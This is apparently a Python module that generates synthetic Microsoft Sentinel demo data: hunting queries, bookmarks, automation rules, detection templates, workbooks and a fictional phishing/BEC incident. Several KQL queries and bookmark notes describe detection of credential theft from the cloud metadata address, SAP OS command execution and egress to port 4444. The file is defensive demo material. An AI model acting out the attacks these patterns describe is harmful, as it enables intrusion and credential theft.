            "category": "SOC Threat Hunts",
            "function_alias": "",
            "function_parameters": "",
            "kind": "hunting_query",
            "tactics": ["PrivilegeEscalation", "Persistence"],
            "techniques": ["T1098", "T1078"],
            "query": (
                "SailPointISC_Events_CL\n"
                "| where Entitlement_s has 'SAP_ALL'\n"
                "| project TimeGenerated, ActorName_s, TargetUpn_s, Entitlement_s, SourceIp_s"
            ),
        },
        {
            "id": "livestream-c2-egress-watch",
            "display_name": "LiveStream: Crown-Jewel Subnet Egress to Rare External Ports",
            "category": "Live Stream Queries",
            "function_alias": "",
            "function_parameters": "",
            "kind": "livestream",
            "tactics": ["CommandAndControl"],
            "techniques": ["T1571"],
            "query": (
                "AZFWNetworkRule\n"
                "| where Action == 'Allow' and DestinationPort in (8443, 9443, 4444)\n"
                "| project TimeGenerated, SourceIp, DestinationIp, DestinationPort"
            ),
        },
    ]


def list_demo_hunting_bookmarks() -> list[dict[str, Any]]:
    """Synthetic Microsoft Sentinel `bookmarks`."""
    c = _demo_consts()
    VICTIM_HOST = c["VICTIM_HOST"]
    ATTACKER_IP = c["ATTACKER_IP"]
    AZURE_VM_HOST = c["AZURE_VM_HOST"]
    return [
        {
            "id": "bm-cloudpivot-imds",
            "display_name": f"Confirmed IMDSv1 ProdWorkerRole Theft on {VICTIM_HOST}",
            "labels": ["CloudPivot", "IMDSv1", "CredentialAccess"],
            "incident_number": 4821,
            "created_by": "hunter-lead@contoso.com",
            "created_at": "2026-11-27T08:15:00Z",
            "notes": f"Java worker spawned curl to 169.254.169.254 immediately after TCP/8443 session from {ATTACKER_IP}.",
            "query": f"SentinelOneActivities_CL | where AgentName_s == '{VICTIM_HOST}' and CommandLine_s has '169.254.169.254'",
        },
        {
            "id": "bm-vm00001-s1-exfil",
            "display_name": f"SentinelOne Confirmed 176 MB Archive POST on {AZURE_VM_HOST}",
            "labels": ["CrownJewel", "Exfiltration", "SentinelOne"],
            "incident_number": 4825,
            "created_by": "dfir-oncall@contoso.com",
            "created_at": "2026-11-27T09:42:00Z",
            "notes": "Verified SHA-256 of /tmp/.cache/exfil-bundle-q4.tar.gz across SentinelOneThreats_CL and DeviceFileEvents.",
            "query": f"SentinelOneThreats_CL | where AgentComputerName_s == '{AZURE_VM_HOST}'",
        },
        {
            "id": "bm-unlinked-sap-sm59",
            "display_name": "Unlinked Hunt Finding: SAP PRD_S4H SM59 OS Command Execution",
            "labels": ["SAP", "LateralMovement", "NeedsIncident"],
            "incident_number": None,
            "created_by": "sap-sec@contoso.com",
            "created_at": "2026-11-27T07:30:00Z",
            "notes": f"Terminal IP {ATTACKER_IP} executed RSBDCOS0 via SM59; not yet linked to Incident #4821.",
            "query": "SAPBTPAuditLog_CL | where TransactionCode_s == 'SM59'",
        },
    ]


def list_demo_automation_rules_and_playbooks() -> dict[str, Any]:
    """Synthetic Sentinel Automation Rules pipeline + Logic Apps Playbook runs + WorkspaceTransform DCRs."""
    DEMO_RESOURCE_GROUP = _demo_consts()["DEMO_RESOURCE_GROUP"]
    rules = [
        {
            "id": "auto-01-vip-tagging",
            "order": 1,
            "display_name": "Auto-Tag-VIP-Executive-Incidents",
            "enabled": True,
            "triggers_on": "Incidents",
            "triggers_when": "Created",
            "conditions_summary": "Account entity matches VIP_Executive_Users watchlist",
            "actions": [
                {"type": "ModifyProperties", "detail": "Add label 'VIP Report', elevate Severity -> High"},
                {"type": "RunPlaybook", "playbook_name": "SOC-VIP-Identity-Context-Enricher"},
            ],
            "health_status": "healthy",
        },
        {
            "id": "auto-02-phishing-triage",
            "order": 2,
            "display_name": "SOC-Phishing-Submission-Auto-Triage",
            "enabled": True,
            "triggers_on": "Incidents",
            "triggers_when": "Created",
            "conditions_summary": "Title contains 'Email reported by user as malware or phish'",
            "actions": [
                {"type": "RunPlaybook", "playbook_name": "SOC-Phishing-URL-And-BEC-Analyzer"},
            ],
            "health_status": "healthy",
        },
        {
            "id": "auto-03-scanner-benign-close",
            "order": 3,
            "display_name": "Auto-Close-Authorized-Scanner-Noise",
            "enabled": True,
            "triggers_on": "Incidents",
            "triggers_when": "Created",
            "conditions_summary": "Source IP in AuthorizedScanners and Severity in (Low, Informational)",
            "actions": [
                {"type": "ModifyProperties", "detail": "Close as BenignPositive ('Authorized vulnerability scan')"},
            ],
            "health_status": "high_volume_benign",
        },
        {
            "id": "auto-04-crownjewel-dfir",
            "order": 4,
            "display_name": "CrownJewel-HighSev-Endpoint-Triage",
            "enabled": True,
            "triggers_on": "Incidents",
            "triggers_when": "Created",
            "conditions_summary": "Severity == High and Label contains 'CrownJewel'",
            "actions": [
                {"type": "RunPlaybook", "playbook_name": "SOC-Endpoint-Forensic-Snapshot"},
            ],
            "health_status": "healthy",
        },
        {
            "id": "auto-05-orphaned-legacy-ti",
            "order": 15,
            "display_name": "Legacy-ThreatIntel-Enrichment-Trigger",
            "enabled": True,
            "triggers_on": "Incidents",
            "triggers_when": "Created",
            "conditions_summary": "All incidents with IP entities",
            "actions": [
                {"type": "RunPlaybook", "playbook_name": "Legacy-RiskIQ-Enrich-Disabled"},
            ],
            "health_status": "broken_target_disabled",
            "issue": "Automation rule is Enabled, but target Logic App 'Legacy-RiskIQ-Enrich-Disabled' is Disabled — causing SentinelHealth failures!",
        },
    ]
    playbooks = [
        {
            "name": "SOC-VIP-Identity-Context-Enricher",
            "resource_group": DEMO_RESOURCE_GROUP,
            "state": "Enabled",
            "runs_7d": 148,
            "failed_runs_7d": 0,
            "avg_duration_ms": 3420,
        },
        {
            "name": "SOC-Phishing-URL-And-BEC-Analyzer",
            "resource_group": DEMO_RESOURCE_GROUP,
            "state": "Enabled",
            "runs_7d": 612,
            "failed_runs_7d": 4,
            "avg_duration_ms": 6850,
        },
        {
            "name": "SOC-Endpoint-Forensic-Snapshot",
            "resource_group": DEMO_RESOURCE_GROUP,
            "state": "Enabled",
            "runs_7d": 9,
            "failed_runs_7d": 0,
            "avg_duration_ms": 14200,
        },
        {
            "name": "Legacy-RiskIQ-Enrich-Disabled",
            "resource_group": DEMO_RESOURCE_GROUP,
            "state": "Disabled",
            "runs_7d": 0,
            "failed_runs_7d": 12,
            "avg_duration_ms": 0,
        },
    ]
    workspace_transforms = [
        {
            "dcr_name": "WorkspaceTransform-AnonymousIP-IncidentFilter",
            "kind": "WorkspaceTransforms",
            "stream": "Microsoft-Table-SecurityIncident",
            "has_transform_kql": True,
            "summary": "Mutates SecurityIncident stream at ingestion before Analytics/Automation evaluation.",
        }
    ]
    return {
        "automation_rules": rules,
        "playbooks": playbooks,
        "workspace_transforms": workspace_transforms,
    }


def list_demo_content_hub_catalog() -> dict[str, Any]:
    """Synthetic Content Hub installed Solutions & ready-to-enable Rule Templates."""
    packages = [
        {"display_name": "Microsoft Defender XDR", "installed_version": "3.0.6", "latest_version": "3.0.8", "update_available": True, "domain": "XDR"},
        {"display_name": "Amazon Web Services", "installed_version": "3.0.3", "latest_version": "3.0.5", "update_available": True, "domain": "Multi-Cloud"},
        {"display_name": "SentinelOne", "installed_version": "3.1.4", "latest_version": "3.1.4", "update_available": False, "domain": "Endpoint EDR"},
        {"display_name": "SAP Applications & BTP", "installed_version": "3.2.1", "latest_version": "3.4.0", "update_available": True, "domain": "ERP / Business Apps"},
        {"display_name": "Microsoft Entra ID", "installed_version": "3.2.0", "latest_version": "3.3.1", "update_available": True, "domain": "Identity"},
        {"display_name": "SailPoint Identity Security Cloud", "installed_version": "3.0.2", "latest_version": "3.0.2", "update_available": False, "domain": "Identity Governance"},
        {"display_name": "Threat Intelligence (NEW)", "installed_version": "3.0.9", "latest_version": "3.1.2", "update_available": True, "domain": "Threat Intel"},
    ]
    ready_templates = [
        {
            "template_id": "tpl-sap-sm59-rfc-exec",
            "display_name": "SAP S/4HANA Sensitive SM59 RFC Destination & OS Command Execution",
            "solution": "SAP Applications & BTP",
            "severity": "High",
            "tactics": ["Execution", "LateralMovement"],
            "techniques": ["T1059", "T1021"],
            "required_tables": ["SAPBTPAuditLog_CL"],
            "all_tables_populated": True,
            "is_enabled_in_workspace": False,
            "sample_kql": (
                "SAPBTPAuditLog_CL\n"
                "| where TimeGenerated > ago(1h)\n"
                "| where TransactionCode_s in ('SM59', 'SE38', 'SU01') or ABAPProgram_s == 'RSBDCOS0'"
            ),
        },
        {
            "template_id": "tpl-aws-root-or-sts-burst",
            "display_name": "AWS CloudTrail External AssumedRole SecretsManager Access",
            "solution": "Amazon Web Services",
            "severity": "High",
            "tactics": ["CredentialAccess", "Collection"],
            "techniques": ["T1555.006", "T1078.004"],
            "required_tables": ["AWSCloudTrail"],
            "all_tables_populated": True,
            "is_enabled_in_workspace": False,
            "sample_kql": (
                "AWSCloudTrail\n"
                "| where TimeGenerated > ago(1h) and EventName == 'GetSecretValue'"
            ),
        },
        {
            "template_id": "tpl-s1-unmitigated-malicious",
            "display_name": "SentinelOne Unresolved Malicious Behavioral Threat Escalation",
            "solution": "SentinelOne",
            "severity": "High",
            "tactics": ["Execution", "CredentialAccess"],
            "techniques": ["T1552.005", "T1059.004"],
            "required_tables": ["SentinelOneThreats_CL"],
            "all_tables_populated": True,
            "is_enabled_in_workspace": False,
            "sample_kql": (
                "SentinelOneThreats_CL\n"
                "| where TimeGenerated > ago(1h) and ConfidenceLevel_s == 'malicious' and IncidentStatus_s != 'resolved'"
            ),
        },
        {
            "template_id": "tpl-sailpoint-emergency-entitlement",
            "display_name": "SailPoint Emergency High-Privilege Entitlement Assignment",
            "solution": "SailPoint Identity Security Cloud",
            "severity": "Medium",
            "tactics": ["PrivilegeEscalation", "Persistence"],
            "techniques": ["T1098"],
            "required_tables": ["SailPointISC_Events_CL"],
            "all_tables_populated": True,
            "is_enabled_in_workspace": False,
            "sample_kql": (
                "SailPointISC_Events_CL\n"
                "| where TimeGenerated > ago(1h) and Operation_s == 'Entitlement_Add' and Entitlement_s has_any ('ADMIN', 'SAP_ALL', 'GLOBAL')"
            ),
        },
    ]
    return {"packages": packages, "ready_templates": ready_templates}


def list_demo_portal_workbooks_fleet() -> list[dict[str, Any]]:
    """Synthetic fleet of saved Azure Portal Workbooks for Fleet Auditor."""
    return [
        {
            "workbook_id": "00000000-0000-4000-8000-00000000b801",
            "display_name": "Operation CloudPivot Executive Command Workbook",
            "category": "sentinel",
            "modified_at": "2026-11-26T14:20:00Z",
            "tile_count": 5,
            "status": "healthy",
            "issues": [],
            "queries": [
                "SecurityIncident | where TimeGenerated > ago(7d) | summarize count() by Severity",
                "SigninLogs | where TimeGenerated > ago(7d) | summarize Failures=countif(ResultType != '0') by bin(TimeGenerated, 2h)",
            ],
        },
        {
            "workbook_id": "00000000-0000-4000-8000-00000000b811",
            "display_name": "Legacy Threat Intelligence Feed Overview (v1)",
            "category": "sentinel",
            "modified_at": "2025-07-11T09:10:00Z",
            "tile_count": 4,
            "status": "deprecated_schema",
            "issues": [
                "References retired legacy table 'ThreatIntelligenceIndicator' — migrate to 'ThreatIntelIndicators'.",
            ],
            "legacy_kql": "ThreatIntelligenceIndicator\n| where TimeGenerated > ago(14d) and Active == true\n| summarize count() by ThreatType, SourceSystem",
            "modernized_kql": "ThreatIntelIndicators\n| where TimeGenerated > ago(14d) and IsActive == true\n| summarize count() by ObservableKey, SourceSystem",
        },
        {
            "workbook_id": "00000000-0000-4000-8000-00000000b812",
            "display_name": "Multi-IdP Okta & Entra Authentication Monitor",
            "category": "sentinel",
            "modified_at": "2025-11-02T17:45:00Z",
            "tile_count": 3,
            "status": "broken_missing_table",
            "issues": [
                "References unpopulated/missing table 'Okta_CL' — tile fails with SEM0100 in workspace.",
            ],
            "legacy_kql": "Okta_CL\n| where TimeGenerated > ago(24h)\n| summarize count() by outcome_result_s",
            "modernized_kql": "SigninLogs\n| where TimeGenerated > ago(24h)\n| summarize count() by ResultType",
        },
        {
            "workbook_id": "00000000-0000-4000-8000-00000000b813",
            "display_name": "Draft Investigation - AWS VPC Raw Dump",
            "category": "sentinel",
            "modified_at": "2025-09-19T22:00:00Z",
            "tile_count": 2,
            "status": "abandoned_draft_and_unbounded",
            "issues": [
                "Abandoned 'Draft' workbook not modified in >400 days.",
                "Contains unbounded query on high-volume table 'AWSVPCFlow' without a TimeGenerated filter.",
            ],
            "legacy_kql": "AWSVPCFlow\n| summarize Bytes=sum(Bytes) by SrcIpAddr, DstIpAddr",
            "modernized_kql": "AWSVPCFlow\n| where TimeGenerated > ago(24h)\n| summarize Bytes=sum(Bytes) by SrcIpAddr, DstIpAddr\n| top 50 by Bytes desc",
        },
    ]


def list_demo_archive_and_search_tables() -> dict[str, Any]:
    """Synthetic Cold-Archive retention tables + lingering `_SRCH` Search Job tables."""
    return {
        "archive_tables": [
            {"table_name": "SecurityEvent", "plan": "Analytics", "hot_retention_days": 90, "total_retention_days": 365, "archive_days": 275, "avg_daily_gb": 5.8},
            {"table_name": "CommonSecurityLog", "plan": "Analytics", "hot_retention_days": 90, "total_retention_days": 365, "archive_days": 275, "avg_daily_gb": 34.0},
            {"table_name": "AWSCloudTrail", "plan": "Analytics", "hot_retention_days": 90, "total_retention_days": 365, "archive_days": 275, "avg_daily_gb": 3.4},
            {"table_name": "BehaviorAnalytics", "plan": "Analytics", "hot_retention_days": 90, "total_retention_days": 365, "archive_days": 275, "avg_daily_gb": 1.2},
            {"table_name": "SAPBTPAuditLog_CL", "plan": "Analytics", "hot_retention_days": 90, "total_retention_days": 365, "archive_days": 275, "avg_daily_gb": 0.14},
        ],
        "search_job_tables": [
            {"table_name": "PCIAudit_Q3_SRCH", "created_days_ago": 42, "estimated_gb": 18.4, "is_temp_stale": False, "recommendation": "Retain until Q3 PCI audit sign-off, then delete _SRCH table."},
            {"table_name": "temp_hunt_198_51_SRCH", "created_days_ago": 95, "estimated_gb": 6.2, "is_temp_stale": True, "recommendation": "Lingering temporary _SRCH table (>90d old) accruing storage charges — review and clean up."},
        ],
        "restore_tables": [],
    }


def list_demo_incident_tasks_and_phishing(incident_number: int) -> dict[str, Any]:
    """Synthetic Defender XDR Unified Incident Tasks + Phishing/BEC Triage context."""
    c = _demo_consts()
    VICTIM_UPN = c["VICTIM_UPN"]
    ATTACKER_IP = c["ATTACKER_IP"]
    tasks = [
        {"id": f"task-{incident_number}-1", "title": "Verify identity blast radius & VIP/Executive Watchlist membership", "status": "Completed", "description": "Check IdentityInfo BlastRadius and VIP_Executive_Users watchlist."},
        {"id": f"task-{incident_number}-2", "title": "Sweep attacker egress IPs across AWSVPCFlow, AZFWNetworkRule & SentinelOne", "status": "InProgress", "description": "Confirm whether secondary hosts communicated with the same C2 infrastructure."},
        {"id": f"task-{incident_number}-3", "title": "Capture host forensic timeline & seal SHA-256 snapshot in Evidence Locker", "status": "New", "description": "Ensure court-grade chain-of-custody snapshot before host isolation."},
        {"id": f"task-{incident_number}-4", "title": "Stage reversible NSG / Entra token revocation in Safe SOAR Approvals", "status": "New", "description": "Require blast-radius precheck before applying containment."},
    ]
    phishing = {
        "incident_number": incident_number,
        "sender_address": "payroll-update@contoso-benefits-portal.evil.example",
        "return_path": "bounce-8812@mailer-relay.evil.example",
        "return_path_mismatch": True,
        "subject": "URGENT: Action Required — Q4 Executive Compensation & Tax Verification",
        "recipient_count": 4,
        "vip_recipients": [VICTIM_UPN, "finance-director@contoso.com"],
        "lure_urls": ["https://entra-token-sync.evil.example/oauth2/authorize"],
        "url_clickers": [
            {"upn": VICTIM_UPN, "clicked_at": "2026-11-27T07:41:12Z", "action": "ClickAllowed", "ip": ATTACKER_IP},
        ],
        "post_click_risky_signins": [
            {"upn": VICTIM_UPN, "ip": ATTACKER_IP, "app": "Azure CLI", "result_type": "0", "risk_level": "high"},
        ],
        "suspicious_inbox_rules": [
            {"upn": "finance-director@contoso.com", "rule_name": "_archive_rss", "action": "MoveToDeletedItems & MarkAsRead"},
        ],
        "foreign_travel_match": False,
        "verdict": "confirmed_credential_phish_and_bec",
        "confidence": 95,
        "recommended_soar_actions": [
            "Revoke Entra refresh sessions for alex@contoso.com and finance-director@contoso.com",
            "Block sender domain & C2 IP 198.51.100.77 via Safe SOAR",
        ],
    }
    return {"tasks": tasks, "phishing_triage": phishing}
